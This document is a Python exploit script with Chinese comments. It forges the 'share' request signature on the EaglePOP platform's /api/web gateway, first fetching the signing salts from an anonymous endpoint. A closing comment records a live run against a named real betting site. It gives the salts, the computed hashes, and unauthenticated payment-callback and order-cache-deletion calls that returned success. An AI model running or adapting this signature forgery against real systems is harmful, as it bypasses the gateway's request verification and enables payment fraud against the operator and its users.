#!/usr/bin/env python3
"""
EaglePOP /api/web/** 网关 share 签名离线伪造
share = md5( md5(shareChatMessage) + s + md5(shareChatRoomMessage) )
s:
  - 无 body: 请求路径，不含 /api 前缀（例 /web/pay/recharge）
  - 有 body: body 的按 key 排序 JSON（平台前端实现；用
            「无 share=10301000 / 带 share=业务错误」差分校准空格与序列化细节）

前置: 匿名 POST /api/web/hall/platform {"domain":"https://<TARGET>"} 取
      data.shareChatMessage / data.shareChatRoomMessage
用法:
  python3 eaglepop_share_forge.py https://<TARGET> /web/pay/recharge
  python3 eaglepop_share_forge.py https://<TARGET> /web/pay/recharge '{"rechargeType":1,"amount":10,"currency":"USD","payConfigId":1}'
  SIGN_ONLY=1 python3 eaglepop_share_forge.py ...   # 只算签名不发送
"""
import hashlib, json, os, sys, urllib.error, urllib.request


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def get_salts(target):
    body = json.dumps({"domain": target, "shareCode": ""}).encode()
    req = urllib.request.Request(
        target.rstrip("/") + "/api/web/hall/platform",
        data=body,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
    )
    data = json.load(urllib.request.urlopen(req, timeout=30))["data"]
    return data["shareChatMessage"], data["shareChatRoomMessage"]


def make_share(path, body, chat, room):
    if body is None or body.strip() == "":
        s = path  # 例 /web/pay/recharge（去掉 /api 前缀）
    else:
        s = json.dumps(json.loads(body), sort_keys=True, separators=(",", ":"))
    return md5(md5(chat) + s + md5(room))


def post(target, path, body, share):
    url = target.rstrip("/") + "/api" + path
    headers = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    if share:
        headers["share"] = share
    req = urllib.request.Request(url, data=(body or "").encode(), headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode(errors="replace")[:500]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")[:500]


if __name__ == "__main__":
    target = sys.argv[1]
    path = sys.argv[2] if len(sys.argv) > 2 else "/web/pay/recharge"
    body = sys.argv[3] if len(sys.argv) > 3 else None
    chat, room = get_salts(target)
    print("salt.chat =", chat, "md5 =", md5(chat))
    print("salt.room =", room, "md5 =", md5(room))
    share = make_share(path, body, chat, room)
    print("share =", share)
    if os.environ.get("SIGN_ONLY") == "1":
        sys.exit(0)
    print("no-share  :", post(target, path, body, ""))
    print("with-share:", post(target, path, body, share))

# ---------------------------------------------------------------------------
# 本案实测（2026-11-11，task#84 / finding_id=754，https://vpbet1.us）
# 盐: shareChatMessage=jackpot  shareChatRoomMessage=bonus
# md5(jackpot)=4c63008d08e93f5a53fd02196488fca5
# md5(bonus)  =78056ebb02cffc14bb7ece14904812dc
# 路径变体 /web/pay/recharge -> 8a020af3300d0c96bce5f9868311a243（已离线复算一致）
# 差分:
#   POST /api/web/pay/recharge {} 无 share
#     -> {"message":"Parameter validation failed","code":"10301000"}
#   同上带 share: 8a020af3300d0c96bce5f9868311a243
#     -> {"code":500,"message":"rechargeType must not be null"}
#   补齐 rechargeType/amount/currency/payConfigId 后
#     -> {"code":401,"message":"Not logged in, please log in first"}
#   未登录 POST /api/web/pay/rechargeCallBack（伪造 share）
#     -> {"code":0,"message":"success"}
#   未登录 POST /api/web/pay/deleteOrderCache {"orderNumber":"1"}（伪造 share）
#     -> {"code":0,"message":"success"}
# 边界：绕过的是网关签名/参数校验层；用户态接口仍校验登录态。
# ---------------------------------------------------------------------------
